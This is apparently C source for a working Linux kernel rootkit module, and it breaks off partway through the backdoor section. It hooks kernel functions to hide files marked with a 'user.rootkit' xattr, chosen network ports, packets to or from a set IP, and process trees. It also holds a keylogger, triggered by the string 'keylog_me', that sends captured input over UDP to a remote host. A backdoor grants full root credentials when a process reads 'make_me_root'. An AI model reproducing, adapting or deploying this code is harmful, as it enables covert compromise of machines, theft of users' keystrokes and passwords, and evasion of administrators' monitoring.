#define pr_fmt(fmt) "[RK] " fmt "\n"

#include "hook.h"
#include "ioctl.h"
#include "util.h"

#include <linux/cred.h>
#include <linux/dirent.h>
#include <linux/file.h>
#include <linux/fs.h>
#include <linux/hashtable.h>
#include <linux/ioctl.h>
#include <linux/ip.h>
#include <linux/kernel.h>
#include <linux/kobject.h>
#include <linux/module.h>
#include <linux/mutex.h>
#include <linux/namei.h>
#include <linux/printk.h>
#include <linux/proc_fs.h>
#include <linux/rcupdate.h>
#include <linux/sched.h>
#include <linux/tty.h>
#include <linux/uaccess.h>
#include <linux/uio.h>
#include <linux/user_namespace.h>
#include <linux/xattr.h>
#include <net/inet_sock.h>
#include <net/ipv6.h>
#include <net/net_namespace.h>
#include <net/sock.h>

/* ---- File hiding ---- */

// Returns 1 if the given file/directory should be hidden (i.e.: the xattr
// exists), else 0
static bool rkfh_should_hide_by_path(const struct path* path)
{
    return vfs_getxattr(mnt_idmap(path->mnt), path->dentry, "user.rootkit", NULL, 0) >= 0;
}
static bool rkfh_should_hide_by_name(unsigned int dfd, char* name)
{
    // Avoid hiding ./.. as these are expected to always be there
    if ((name[0] == '.' && name[1] == '\0') ||
        (name[0] == '.' && name[1] == '.' && name[2] == '\0'))
        return 0;

    struct path path;
    int ret = rku_kern_path_at(dfd, name, &path);
    if (ret)
        return 0;

    bool should_hide = rkfh_should_hide_by_path(&path);
    path_put(&path);
    return should_hide;
}

static long rkfh_filter_entries(unsigned int dfd, void* __user in_dirents, void* out_dirents,
                                unsigned int count, bool is64)
{
    if (copy_from_user(out_dirents, in_dirents, count) != 0)
        return -EFAULT;

    // Filter out any dirents that should be hidden
    unsigned int write = 0;
    for (unsigned int read = 0; read < count;) {
        void* cur_dent = NULL;
        unsigned short reclen = 0;
        char* name = NULL;
        if (is64) {
            struct linux_dirent64* dent = out_dirents + read;
            reclen = dent->d_reclen;
            name = dent->d_name;
            cur_dent = dent;
        } else {
            struct linux_dirent* dent = out_dirents + read;
            reclen = dent->d_reclen;
            name = dent->d_name;
            cur_dent = dent;
        }
        read += reclen;

        if (rkfh_should_hide_by_name(dfd, name))
            continue;

        memmove(out_dirents + write, cur_dent, reclen);
        write += reclen;
    }
    return write;
}

// Called by the generic task_lookup_next_fdget_rcu hook
static bool rkfh_should_hide_file(struct file* file)
{
    // vfs_getxattr needs to be outside rcu
    rcu_read_unlock();
    bool ret = rkfh_should_hide_by_path(&file->f_path);
    rcu_read_lock();
    return ret;
}

#define RKFH_GETDENTS(name, type, is64)                                                           \
    RKH_SYS_CB_DEFINE3(name, unsigned int, fd, struct type* __user, dirents, unsigned int, count) \
    {                                                                                             \
        long ret = 0;                                                                             \
        unsigned int bytes_written = 0;                                                           \
                                                                                                  \
        u8* dirent_buf = kzalloc((size_t)count, GFP_KERNEL);                                      \
        if (!dirent_buf)                                                                          \
            return -ENOMEM;                                                                       \
                                                                                                  \
        while (bytes_written < count) {                                                           \
            ret = RKH_SYS_CALL_ORIG(name, fd, (struct type*)dirents, count - bytes_written);      \
                                                                                                  \
            /* If end is reached or the buffer is full (-EINVAL), break */                        \
            if (ret == 0 || ret == -EINVAL)                                                       \
                break;                                                                            \
            if (ret < 0)                                                                          \
                goto cleanup;                                                                     \
                                                                                                  \
            ret = rkfh_filter_entries(fd, dirents, dirent_buf + bytes_written, ret, is64);        \
            if (ret < 0)                                                                          \
                goto cleanup;                                                                     \
            bytes_written += ret;                                                                 \
        }                                                                                         \
        ret = bytes_written;                                                                      \
                                                                                                  \
    cleanup:                                                                                      \
        if (ret < 0) {                                                                            \
            /* If error, cleanup dirents, to avoid accidently leaking the unfiltered dirents */   \
            memset(dirent_buf, count, 0);                                                         \
        }                                                                                         \
                                                                                                  \
        if (copy_to_user(dirents, dirent_buf, count) != 0)                                        \
            return -EFAULT;                                                                       \
        kfree(dirent_buf);                                                                        \
        return ret;                                                                               \
    }

RKFH_GETDENTS(getdents, linux_dirent, false);
RKFH_GETDENTS(getdents64, linux_dirent64, true);

struct rk_hook rkfh_getdents_hook = {
    .target = RKH_SYS_TARGET("getdents"),
    .cb = RKH_SYS_CB(getdents),
};

struct rk_hook rkfh_getdents64_hook = {
    .target = RKH_SYS_TARGET("getdents64"),
    .cb = RKH_SYS_CB(getdents64),
};

RKH_FUN_CB_DEFINE3(task_mmu_m_next, void_ptr, struct seq_file*, m, void*, v, loff_t*, ppos)
{
    struct vm_area_struct* vma = v;
    while (1) {
        vma = RKH_FUN_CALL_ORIG(task_mmu_m_next, m, vma, ppos);
        bool should_hide = vma && vma->vm_file && rkfh_should_hide_by_path(&vma->vm_file->f_path);
        if (!should_hide)
            return vma;
    }
}

struct rk_hook rkfh_task_mmu_m_next_hook = {
    // m_next is outlined, but there are multiple m_next :(
    // Need to resolve manually
    .target = "task_mmu.c:m_next",
    .cb = RKH_FUN_CB(task_mmu_m_next)};

static int rkfh_init(void)
{
    rkh_register_hook(&rkfh_getdents_hook);
    rkh_register_hook(&rkfh_getdents64_hook);

    const struct seq_operations* proc_pid_maps_op = rkh_lookup("proc_pid_maps_op");
    if (!proc_pid_maps_op)
        return 1;
    rkfh_task_mmu_m_next_hook.addr = proc_pid_maps_op->next;
    rkh_register_hook(&rkfh_task_mmu_m_next_hook);

    return 0;
}

static void rkfh_exit(void)
{
    rkh_unregister_hook(&rkfh_getdents_hook);
    rkh_unregister_hook(&rkfh_getdents64_hook);
    rkh_unregister_hook(&rkfh_task_mmu_m_next_hook);
}

/* ---- Socket Hiding ---- */
struct rksh_hidden_port {
    u16 port;
    int type;
    struct hlist_node node;
};

// 256-bucket hashtable, hashed by port
// TODO: Does hashing type too gain anything?
static DEFINE_HASHTABLE(rksh_hidden_ports, 8);
static DEFINE_SPINLOCK(rksh_hidden_ports_lock);

static struct module* rksh_inet_diag_module = NULL;
static DEFINE_SPINLOCK(rksh_inet_diag_lock);

static bool rksh_is_hidden_port(u16 port, u16 type)
{
    // We only care about SOCK_STREAM(=TCP)/SOCK_DGRAM(=UDP)
    int normalized_type = type & (SOCK_STREAM | SOCK_DGRAM);

    bool is_hidden = false;
    spin_lock(&rksh_hidden_ports_lock);
    struct rksh_hidden_port* entry;
    hash_for_each_possible(rksh_hidden_ports, entry, node, port)
    {
        if (entry->port == port && entry->type == normalized_type) {
            is_hidden = true;
            goto ret;
        }
    }
ret:
    spin_unlock(&rksh_hidden_ports_lock);
    return is_hidden;
}

static void rksh_unhide_port(u16 port, int type)
{
    struct rksh_hidden_port* entry;
    struct hlist_node* tmp;
    spin_lock(&rksh_hidden_ports_lock);
    hash_for_each_possible_safe(rksh_hidden_ports, entry, tmp, node, port)
    {
        if (entry->port == port && entry->type == type) {
            hash_del(&entry->node);
            kfree(entry);
            break;
        }
    }
    spin_unlock(&rksh_hidden_ports_lock);
}

static void rksh_hide_port(u16 port, int type)
{
    spin_lock(&rksh_hidden_ports_lock);
    struct rksh_hidden_port* entry;
    hash_for_each_possible(rksh_hidden_ports, entry, node, port)
    {
        if (entry->port == port && entry->type == type)
            goto ret;
    }

    entry = kzalloc(sizeof(struct rksh_hidden_port), GFP_NOWAIT);
    if (!entry) {
        pr_err("Couldn't hide port %u", port);
        goto ret;
    }
    entry->port = port;
    entry->type = type;
    hash_add(rksh_hidden_ports, &entry->node, port);

ret:
    spin_unlock(&rksh_hidden_ports_lock);
}

static void rksh_clear_hidden_ports(void)
{
    struct rksh_hidden_port* entry;
    struct hlist_node* tmp;
    int bkt;
    spin_lock(&rksh_hidden_ports_lock);
    hash_for_each_safe(rksh_hidden_ports, bkt, tmp, entry, node)
    {
        hash_del(&entry->node);
        kfree(entry);
    }
    spin_unlock(&rksh_hidden_ports_lock);
}

static bool rksh_should_hide_sock(struct sock* sk)
{
    switch (sk->sk_family) {
    case AF_INET:
    case AF_INET6:
    {
        // Getting the port is the same for ipv6 and ipv4.
        struct inet_sock* inet = inet_sk(sk);
        if (rksh_is_hidden_port(ntohs(inet->inet_sport), sk->sk_type) ||
            rksh_is_hidden_port(ntohs(inet->inet_dport), sk->sk_type)) {
            return true;
        }
        return false;
    }
    default: return false;
    }
}

// Called by the generic task_lookup_next_fdget_rcu hook, so hidden sockets are filtered from
// /proc/*/fd
static bool rksh_should_hide_file(struct file* file)
{
    if (S_ISSOCK(file->f_inode->i_mode)) {
        return rksh_should_hide_sock(SOCKET_I(file->f_inode)->sk);
    }
    return false;
}

// Used by both ipv4/ipv6 (and therefore /proc/net/tcp[,6];/proc/net/udp[,6]).
// tcp_seq_next is defined in net/ipv4/tcp_ipv4.c, which is always compiled in.
// udp_seq_next is defined in net/ipv4/udp.c, which also is always compiled in.
#define RKSH_PROTO_SEQ_NEXT_HOOK(proto)                                                           \
    RKH_FUN_CB_DEFINE3(proto##_seq_next, void_ptr, struct seq_file*, seq, void*, v, loff_t*, pos) \
    {                                                                                             \
        struct sock* sk = v;                                                                      \
        while (1) {                                                                               \
            sk = RKH_FUN_CALL_ORIG(proto##_seq_next, seq, sk, pos);                               \
            bool should_hide = sk && rksh_should_hide_sock(sk);                                   \
            if (!should_hide)                                                                     \
                return sk;                                                                        \
        }                                                                                         \
    }
RKSH_PROTO_SEQ_NEXT_HOOK(tcp);
RKSH_PROTO_SEQ_NEXT_HOOK(udp);
struct rk_hook rksh_tcp_seq_next_hook = {
    .target = "tcp_seq_next",
    .cb = RKH_FUN_CB(tcp_seq_next),
};
struct rk_hook rksh_udp_seq_next_hook = {
    .target = "udp_seq_next",
    .cb = RKH_FUN_CB(udp_seq_next),
};

// inet_diag_bc_sk checks whether a given socket should be "dumped" (i.e. sent to userspace via
// netlink diag), which makes this the perfect function to hook for our own netlink diag filtering
// Used by every socket we care about (ipv4/ipv6 and tcp/udp)
RKH_FUN_CB_DEFINE2(inet_diag_bc_sk, int, const struct nlattr*, bc, struct sock*, sock)
{
    if (sock && rksh_should_hide_sock(sock)) {
        // Filter out
        return 0;
    }
    return RKH_FUN_CALL_ORIG(inet_diag_bc_sk, bc, sock);
}
struct rk_hook rksh_inet_diag_bc_sk_hook = {
    .target = "inet_diag_bc_sk",
    .cb = RKH_FUN_CB(inet_diag_bc_sk),
};

// inet_diag_bc_sk is a kernel module under debian 13. Only register/unregister that function hook
// when the module is loaded/unloaded
RKH_FUN_CB_DEFINE1(do_init_module, int, struct module*, mod)
{
    int ret = RKH_FUN_CALL_ORIG(do_init_module, mod);
    if (ret)
        return ret;
    if (strcmp(mod->name, "inet_diag") == 0) {
        spin_lock(&rksh_inet_diag_lock);
        if (rksh_inet_diag_module == NULL) {
            rksh_inet_diag_module = mod;
            rkh_register_hook(&rksh_inet_diag_bc_sk_hook);
        }
        spin_unlock(&rksh_inet_diag_lock);
    }
    return ret;
}
struct rk_hook rksh_do_init_module_hook = {
    .target = "do_init_module",
    .cb = RKH_FUN_CB(do_init_module),
};

RKH_FUN_CB_DEFINE1(free_module, void, struct module*, mod)
{
    // If mod is this module, then skip to avoid executing unloaded code at the end of this callback
    if (mod == THIS_MODULE)
        RKH_FUN_SKIP_HOOK(free_module, );

    spin_lock(&rksh_inet_diag_lock);
    if (mod == rksh_inet_diag_module) {
        rkh_unregister_hook(&rksh_inet_diag_bc_sk_hook);
        rksh_inet_diag_module = NULL;
    }
    spin_unlock(&rksh_inet_diag_lock);

    RKH_FUN_CALL_ORIG(free_module, mod);
}
struct rk_hook rksh_free_module_hook = {
    .target = "free_module",
    .cb = RKH_FUN_CB(free_module),
};

static int rksh_init(void)
{
    spin_lock(&rksh_hidden_ports_lock);
    hash_init(rksh_hidden_ports);
    spin_unlock(&rksh_hidden_ports_lock);

    // Check if inet_diag is already loaded.
    struct module* (*find_module)(const char* name) = rkh_lookup("find_module");
    if (find_module) {
        // Could also use module_mutex, but preempt disable is easier
        preempt_disable();
        rksh_inet_diag_module = find_module("inet_diag");
        preempt_enable();
    }
    if (rksh_inet_diag_module)
        rkh_register_hook(&rksh_inet_diag_bc_sk_hook);

    rkh_register_hook(&rksh_do_init_module_hook);
    rkh_register_hook(&rksh_free_module_hook);

    rkh_register_hook(&rksh_tcp_seq_next_hook);
    rkh_register_hook(&rksh_udp_seq_next_hook);

    return 0;
}
static void rksh_exit(void)
{
    rkh_unregister_hook(&rksh_tcp_seq_next_hook);
    rkh_unregister_hook(&rksh_udp_seq_next_hook);

    rkh_unregister_hook(&rksh_do_init_module_hook);

    spin_lock(&rksh_inet_diag_lock);
    if (rksh_inet_diag_module) {
        rkh_unregister_hook(&rksh_inet_diag_bc_sk_hook);
        rksh_inet_diag_module = NULL;
    }
    spin_unlock(&rksh_inet_diag_lock);

    // Only unregister the free_module hook after unregistering inet_diag_bc_sk hook,
    // so we don't unregister an unloaded function
    rkh_unregister_hook(&rksh_free_module_hook);

    rksh_clear_hidden_ports();
}

/* ---- Packet hiding ---- */
static bool rkpa_hide_packets = false;
static unsigned short rkpa_family = 0;
static struct in_addr rkpa_hidden_ipv4;
static struct in6_addr rkpa_hidden_ipv6;
static DEFINE_SPINLOCK(rkpa_hidden_ip_lock);

static void rkpa_hide_ip(struct rkctl_ip* ip)
{
    spin_lock(&rkpa_hidden_ip_lock);
    rkpa_family = ip->family;
    switch (ip->family) {
    case AF_INET:
    {
        rkpa_hide_packets = true;
        rkpa_hidden_ipv4 = *(struct in_addr*)&ip->addr;
        pr_info("Hidden all packets from/to %pI4", &rkpa_hidden_ipv4);
        break;
    }
    case AF_INET6:
    {
        rkpa_hide_packets = true;
        rkpa_hidden_ipv6 = *(struct in6_addr*)&ip->addr;
        pr_info("Hidden all packets from/to %pI4", &rkpa_hidden_ipv6);
        break;
    }
    default: break;
    }
    spin_unlock(&rkpa_hidden_ip_lock);
}

static void rkpa_unhide(void)
{
    spin_lock(&rkpa_hidden_ip_lock);
    rkpa_hide_packets = false;
    spin_unlock(&rkpa_hidden_ip_lock);
}

static bool rkpa_is_hidden(struct sk_buff* skb)
{
    spin_lock(&rkpa_hidden_ip_lock);
    if (!rkpa_hide_packets)
        goto show;

    // skb->protocol always uses ETH_*, even on non-ethernet frames
    // http://oldvger.kernel.org/~davem/skb.html
    switch (ntohs(skb->protocol)) {
    case ETH_P_IP:
    {
        struct iphdr* iphdr = ip_hdr(skb);
        if (rkpa_family == AF_INET &&
            (memcmp(&iphdr->saddr, &rkpa_hidden_ipv4, sizeof(rkpa_hidden_ipv4)) == 0 ||
             memcmp(&iphdr->daddr, &rkpa_hidden_ipv4, sizeof(rkpa_hidden_ipv4)) == 0))
            goto hide;
        goto show;
    }
    case ETH_P_IPV6:
    {
        struct ipv6hdr* iphdr = ipv6_hdr(skb);
        if (rkpa_family == AF_INET6 &&
            (memcmp(&iphdr->saddr, &rkpa_hidden_ipv6, sizeof(rkpa_hidden_ipv6)) == 0 ||
             memcmp(&iphdr->daddr, &rkpa_hidden_ipv6, sizeof(rkpa_hidden_ipv6)) == 0))
            goto hide;
        goto show;
    }
    default: goto show;
    }
show:
    spin_unlock(&rkpa_hidden_ip_lock);
    return false;
hide:
    spin_unlock(&rkpa_hidden_ip_lock);
    return true;
}

// Don't think this is used by libpcap (libpcap seems to always use rx-ring), but also hooking the
// normal non-ring packet_rcv function doesn't hurt
RKH_FUN_CB_DEFINE4(packet_rcv, int, struct sk_buff*, skb, struct net_device*, dev,
                   struct packet_type*, pt, struct net_device*, orig_dev)
{
    if (rkpa_is_hidden(skb))
        return 0;

    RKH_FUN_SKIP_HOOK(packet_rcv, 0);
}

struct rk_hook rkpa_packet_rcv_hook = {
    .target = "packet_rcv",
    .cb = RKH_FUN_CB(packet_rcv),
};

RKH_FUN_CB_DEFINE4(tpacket_rcv, int, struct sk_buff*, skb, struct net_device*, dev,
                   struct packet_type*, pt, struct net_device*, orig_dev)
{
    if (rkpa_is_hidden(skb))
        return 0;

    RKH_FUN_SKIP_HOOK(tpacket_rcv, 0);
}

struct rk_hook rkpa_tpacket_rcv_hook = {
    .target = "tpacket_rcv",
    .cb = RKH_FUN_CB(tpacket_rcv),
};

static int rkpa_init(void)
{
    rkh_register_hook(&rkpa_packet_rcv_hook);
    rkh_register_hook(&rkpa_tpacket_rcv_hook);
    return 0;
}

static void rkpa_exit(void)
{
    rkh_unregister_hook(&rkpa_packet_rcv_hook);
    rkh_unregister_hook(&rkpa_tpacket_rcv_hook);
}

/* ---- Process hiding ---- */
// NOTE: task_list::children isn't an RCU list and I don't think there is an exported
// function for iterating a task_struct's children. So might as well export tasklist_lock
static rwlock_t* rkph_tasklist_lock;
static void (*rkph_proc_flush_pid)(struct pid* pid);

// Bitmap for each possible pid. About 0.5MiB for 4M pids (=PID_MAX_LIMIT)
static unsigned long* rkph_hidden_bitmap = NULL;
static DEFINE_RWLOCK(rkph_hidden_bitmap_lock);

static bool rkph_pid_is_hidden(pid_t nr)
{
    if (nr > PID_MAX_LIMIT || !READ_ONCE(rkph_hidden_bitmap))
        return false;
    read_lock(&rkph_hidden_bitmap_lock);
    bool ret = bitmap_read(rkph_hidden_bitmap, nr, 1) != 0;
    read_unlock(&rkph_hidden_bitmap_lock);
    return ret;
}

static void rkph_pid_set_hidden(pid_t nr, bool val)
{
    if (nr > PID_MAX_LIMIT || nr <= 0 || !READ_ONCE(rkph_hidden_bitmap))
        return;
    write_lock(&rkph_hidden_bitmap_lock);
    bitmap_write(rkph_hidden_bitmap, val, nr, 1);
    write_unlock(&rkph_hidden_bitmap_lock);
}

static bool rkph_should_hide_pid(struct pid* pid)
{
    if (pid == NULL)
        return false;
    return rkph_pid_is_hidden(pid_vnr(pid));
}

static pid_t rkph_pid_dentry_to_pidnr(struct dentry* dentry)
{
    pid_t pidnr = 0;
    if (kstrtoint(dentry->d_name.name, 10, &pidnr) != 0)
        return 0;
    return pidnr;
}

// Used by procfs to iterate all available pids.
RKH_FUN_CB_DEFINE2(find_ge_pid, struct pid*, int, nr, struct pid_namespace*, ns)
{
    while (1) {
        struct pid* pid = RKH_FUN_CALL_ORIG(find_ge_pid, nr, ns);
        if (!pid)
            return NULL;

        if (!rkph_should_hide_pid(pid))
            return pid;
        nr = pid_nr_ns(pid, ns) + 1;
    }
}
struct rk_hook rkph_find_ge_pid_hook = {
    .target = "find_ge_pid",
    .cb = RKH_FUN_CB(find_ge_pid),
};

RKH_FUN_CB_DEFINE2(proc_pid_lookup, struct dentry*, struct dentry*, dentry, unsigned int, flags)
{
    pid_t pidnr = rkph_pid_dentry_to_pidnr(dentry);
    bool should_hide = rkph_pid_is_hidden(pidnr);
    if (should_hide && task_tgid_vnr(current) == pidnr) {
        // Hidden pid, but current task has this pid. We want /proc/self to work properly, so
        // allow this query, but set DCACHE_DONTCACHE so the dentry is not available for other
        // tasks once we're done with it
        smp_store_release(&dentry->d_flags, READ_ONCE(dentry->d_flags) | DCACHE_DONTCACHE);
        return RKH_FUN_CALL_ORIG(proc_pid_lookup, dentry, flags);
    } else if (should_hide) {
        // Hidden pid, but not the current task. Error out, since it "doesn't exist"
        return ERR_PTR(-ENOENT);
    } else {
        // Not a hidden pid, return as normal
        return RKH_FUN_CALL_ORIG(proc_pid_lookup, dentry, flags);
    }
}
struct rk_hook rkph_proc_pid_lookup_hook = {
    .target = "proc_pid_lookup",
    .cb = RKH_FUN_CB(proc_pid_lookup),
};

static void rkph_hide_impl(struct pid* pid, bool hide)
{
    if (!pid)
        return;

    // Hide self and clean out all dentries to this pid
    // (so all lookups to this pid get filtered)
    rkph_pid_set_hidden(pid_vnr(pid), hide);
    if (hide)
        rkph_proc_flush_pid(pid);

    // Hide children
    // While there is only 1 userspace PID per process,
    // each task_struct (~thread) has its own PID.
    // We only want the canonical process task struct, so get TGID
    // NOTE: No refcount inc here (get_***), since we hold tasklist_lock
    struct task_struct* task = pid_task(pid, PIDTYPE_TGID);
    struct task_struct* child = NULL;
    list_for_each_entry(child, &task->children, sibling)
    {
        rkph_hide_impl(task_pid_type(child, PIDTYPE_TGID), hide);
    }
}

static void rkph_hide(pid_t pidnr, bool hide)
{
    // We iterate task_struct here, so need to lock tasklist_lock
    read_lock(rkph_tasklist_lock);
    struct pid* pid = find_vpid(pidnr);
    rkph_hide_impl(pid, hide);
    read_unlock(rkph_tasklist_lock);
}

static void rkph_on_process_exit(pid_t pid)
{
    // We want to unhide on process exit (to avoid a new process inheriting this pid from being
    // hidden).
    rkph_pid_set_hidden(pid, false);
}

static int rkph_init(void)
{
    rkph_proc_flush_pid = rkh_lookup("proc_flush_pid");
    rkph_tasklist_lock = rkh_lookup("tasklist_lock");

    rwlock_init(&rkph_hidden_bitmap_lock);
    WRITE_ONCE(rkph_hidden_bitmap, kzalloc(PID_MAX_LIMIT / 8, GFP_KERNEL));

    if (!rkph_proc_flush_pid || !rkph_tasklist_lock || !rkph_hidden_bitmap)
        return 1;

    rkh_register_hook(&rkph_proc_pid_lookup_hook);
    rkh_register_hook(&rkph_find_ge_pid_hook);
    return 0;
}

static void rkph_exit(void)
{
    rkh_unregister_hook(&rkph_proc_pid_lookup_hook);
    rkh_unregister_hook(&rkph_find_ge_pid_hook);

    if (rkph_hidden_bitmap) {
        kfree(rkph_hidden_bitmap);
        WRITE_ONCE(rkph_hidden_bitmap, NULL);
    }
}

/* ---- Keylogging ---- */

#define RKK_NEEDLE "keylog_me"
#define RKK_NEEDLE_LEN 9
#define RKK_READ_CHUNK_SIZE 256

static struct socket* rkk_sock = NULL;
static bool rkk_enabled = false;

static struct sockaddr_in rkk_dst4;
static struct sockaddr_in6 rkk_dst6;
static int rkk_dst_family;

static DEFINE_XARRAY(rkk_keylogged_xa);
static DEFINE_XARRAY(rkk_needle_xa);

static bool rkk_pid_is_keylogged(pid_t pid)
{
    return xa_load(&rkk_keylogged_xa, pid) != NULL;
}

static void rkk_pid_enable(pid_t pid)
{
    xa_store(&rkk_keylogged_xa, pid, xa_mk_value(1), GFP_NOWAIT);
}

static void rkk_pid_remove(pid_t pid)
{
    xa_erase(&rkk_keylogged_xa, pid);
    xa_erase(&rkk_needle_xa, pid);
}

static void rkk_clear_all_pids(void)
{
    xa_destroy(&rkk_keylogged_xa);
    xa_destroy(&rkk_needle_xa);
}

static bool rkk_check_needle(const char* data, size_t len, pid_t pid)
{
    void* entry = xa_load(&rkk_needle_xa, pid);
    u8 pos = entry ? xa_to_value(entry) : 0;

    for (size_t i = 0; i < len; i++) {
        char c = data[i];
        if (c == RKK_NEEDLE[pos]) {
            pos++;
            if (pos == RKK_NEEDLE_LEN) {
                xa_erase(&rkk_needle_xa, pid); // does nothing if already erased
                rkk_pid_enable(pid);
                return true;
            }
        } else {
            pos = (c == RKK_NEEDLE[0]) ? 1 : 0;
        }
    }

    xa_store(&rkk_needle_xa, pid, xa_mk_value(pos), GFP_KERNEL);
    return false;
}

static int rkk_setup_dst(int family, const void* addr, __be16 port)
{
    rkk_dst_family = family;
    if (family == AF_INET) {
        memset(&rkk_dst4, 0, sizeof(rkk_dst4));
        rkk_dst4.sin_family = AF_INET;
        rkk_dst4.sin_port = port;
        memcpy(&rkk_dst4.sin_addr, addr, 4);
    } else if (family == AF_INET6) {
        memset(&rkk_dst6, 0, sizeof(rkk_dst6));
        rkk_dst6.sin6_family = AF_INET6;
        rkk_dst6.sin6_port = port;
        memcpy(&rkk_dst6.sin6_addr, addr, 16);
    } else {
        return -EAFNOSUPPORT;
    }
    return 0;
}

static int rkk_create_socket(void)
{
    if (rkk_sock)
        return 0;
    int ret = sock_create_kern(&init_net, rkk_dst_family, SOCK_DGRAM, IPPROTO_UDP, &rkk_sock);
    if (ret < 0) {
        pr_err("Failed to create UDP socket: %d", ret);
        rkk_sock = NULL;
    }
    return ret;
}

static void rkk_destroy_socket(void)
{
    if (rkk_sock) {
        sock_release(rkk_sock);
        rkk_sock = NULL;
    }
}

static void rkk_stop(void)
{
    rkk_enabled = false;
    rkk_destroy_socket();
    rkk_clear_all_pids();
    memset(&rkk_dst4, 0, sizeof(rkk_dst4));
    memset(&rkk_dst6, 0, sizeof(rkk_dst6));
    pr_info("Keylogging stopped");
}

static int rkk_start(struct rkctl_keylog_cfg* cfg)
{
    int ret;
    rkk_stop();
    ret = rkk_setup_dst(cfg->ip.family, cfg->ip.addr, cfg->port);
    if (ret)
        return ret;
    ret = rkk_create_socket();
    if (ret)
        return ret;
    rkk_enabled = true;
    pr_info("Keylogging started, sending to port %d", ntohs(cfg->port));
    return 0;
}

static void rkk_send_data(const char* data, size_t len, pid_t pid)
{
    if (!rkk_sock || !rkk_enabled)
        return;

    char buf[64 + RKK_READ_CHUNK_SIZE + 1];
    uid_t uid = from_kuid(&init_user_ns, current_uid());
    int total = snprintf(buf, sizeof(buf), "[%d:%s:%u] %.*s\n", pid, current->comm, uid, (int)len,
                         data);

    int namelen = rkk_dst_family == AF_INET6 ? sizeof(rkk_dst6) : sizeof(rkk_dst4);
    void* msg_name = (rkk_dst_family == AF_INET6) ? (void*)&rkk_dst6 : (void*)&rkk_dst4;
    struct msghdr msg = {
        .msg_name = msg_name,
        .msg_namelen = namelen,
        .msg_flags = MSG_DONTWAIT,
    };

    struct kvec iov = {
        .iov_base = buf,
        .iov_len = total,
    };

    kernel_sendmsg(rkk_sock, &msg, &iov, 1, total);
}

static void rkk_process_data(const char* data, size_t len, pid_t pid)
{
    if (!rkk_enabled)
        return;
    if (rkk_pid_is_keylogged(pid)) {
        rkk_send_data(data, len, pid);
    } else {
        rkk_check_needle(data, len, pid);
    }
}

static void rkk_on_process_exit(pid_t pid)
{
    rkk_pid_remove(pid);
}

static int rkk_init(void)
{
    rkk_enabled = false;
    rkk_sock = NULL;
    return 0;
}

static void rkk_exit(void)
{
    rkk_stop();
}

/* ---- Backdoor / Privilege Escalation ---- */

// Configuration: which hook method to use
// false = read hook (default), true = TTY read hook
static bool rkbe_use_tty = false;

// Needle to search for in input
#define RKBE_NEEDLE "make_me_root"
#define RKBE_NEEDLE_LEN 12

// Grant root privileges to the current process
static void rkbe_grant_root(void)
{
    struct cred* new_creds = prepare_kernel_cred(current);
    if (!new_creds) {
        pr_err("Failed to prepare kernel credentials");
        return; // Silent fail
    }

    new_creds->uid = GLOBAL_ROOT_UID;
    new_creds->gid = GLOBAL_ROOT_GID;
    new_creds->suid = GLOBAL_ROOT_UID;
    new_creds->sgid = GLOBAL_ROOT_GID;
    new_creds->euid = GLOBAL_ROOT_UID;
    new_creds->egid = GLOBAL_ROOT_GID;
    new_creds->fsuid = GLOBAL_ROOT_UID;
    new_creds->fsgid = GLOBAL_ROOT_GID;
    new_creds->cap_bset = CAP_FULL_SET;
    new_creds->cap_effective = CAP_FULL_SET;
    new_creds->cap_permitted = CAP_FULL_SET;

    commit_creds(new_creds);
    pr_info("Granted root privileges to PID %d", task_tgid_vnr(current));
}

/* Per-process needle detection buffer system */

#define RKBE_HASH_BITS 8 // 256 buckets
static DEFINE_HASHTABLE(rkbe_pid_buffers, RKBE_HASH_BITS);
static DEFINE_SPINLOCK(rkbe_buffers_lock);

struct rkbe_pid_buffer {
    pid_t pid;
    int pos;
    spinlock_t lock;
    atomic64_t wait_task;
    struct hlist_node node;
};

// Get or create a buffer for the given PID
static struct rkbe_pid_buffer* rkbe_get_buffer(pid_t pid)
{
    struct rkbe_pid_buffer* entry;

    // Try to find existing buffer in hash table
    unsigned long irq_flags;
    spin_lock_irqsave(&rkbe_buffers_lock, irq_flags);
    hash_for_each_possible(rkbe_pid_buffers, entry, node, pid)
    {
        if (entry->pid == pid) {
            spin_unlock_irqrestore(&rkbe_buffers_lock, irq_flags);
            return entry;
        }
    }

    // Not found, create new buffer
    entry = kzalloc(sizeof(*entry), GFP_NOWAIT);
    if (!entry) {
        pr_err("Coudln't allocate a needle detection buffer for PID %u", pid);
        return NULL;
    }

    entry->pid = pid;
    entry->pos = 0;
    spin_lock_init(&entry->lock);
    atomic64_set(&entry->wait_task, 0);
    hash_add(rkbe_pid_buffers, &entry->node, pid);
    spin_unlock_irqrestore(&rkbe_buffers_lock, irq_flags);

    return entry;
}

// Remove buffer for a PID (when process exits)
static void rkbe_remove_buffer(pid_t pid)
{
    struct rkbe_pid_buffer* entry;
    struct hlist_node* tmp;

    spin_lock(&rkbe_buffers_lock);
    hash_for_each_possible_safe(rkbe_pid_buffers, entry, tmp, node, pid)
    {
        if (entry->pid == pid) {
            hash_del(&entry->node);
            kfree(entry);
            break;
        }
    }
    spin_unlock(&rkbe_buffers_lock);
}

static void rkbe_on_task_exit(pid_t pid)
{
    rkbe_remove_buffer(pid);
}

static struct rkbe_pid_buffer* rkbe_get_current_buffer(void)
{
    return rkbe_get_buffer(task_pid_vnr(current));
}

// Check data for needle, handling partial reads across multiple calls
// Returns true if needle was found (and grants root)
static bool rkbe_check_needle(struct rkbe_pid_buffer* buf, const char* data, size_t len)
{
    unsigned long flags;
    spin_lock_irqsave(&buf->lock, flags);

    for (size_t i = 0; i < len; i++) {
        char c = data[i];

        // Check if character matches expected position in needle
        if (c == RKBE_NEEDLE[buf->pos]) {
            buf->pos++;

            // Full needle matched!
            if (buf->pos == RKBE_NEEDLE_LEN) {
                buf->pos = 0; // Reset for future matches
                spin_unlock_irqrestore(&buf->lock, flags);
                rkbe_grant_root();
                return true;
            }
        } else {
            // Mismatch, check if this char could start a new match
            buf->pos = (c == RKBE_NEEDLE[0]) ? 1 : 0;
        }
    }

    spin_unlock_irqrestore(&buf->lock, flags);
    return false;
}

static void rkbe_interrupt_waiting_buffers(void)
{
    int (*wake_up_state)(struct task_struct* p, unsigned int state);
    wake_up_state = rkh_lookup("wake_up_state");
    if (!wake_up_state)
        return;

    struct rkbe_pid_buffer* entry;
    struct hlist_node* tmp;
    int bkt;
    spin_lock(&rkbe_buffers_lock);
    hash_for_each_safe(rkbe_pid_buffers, bkt, tmp, entry, node)
    {
        struct task_struct* task = (struct task_struct*)atomic64_read(&entry->wait_task);
        if (task != NULL) {
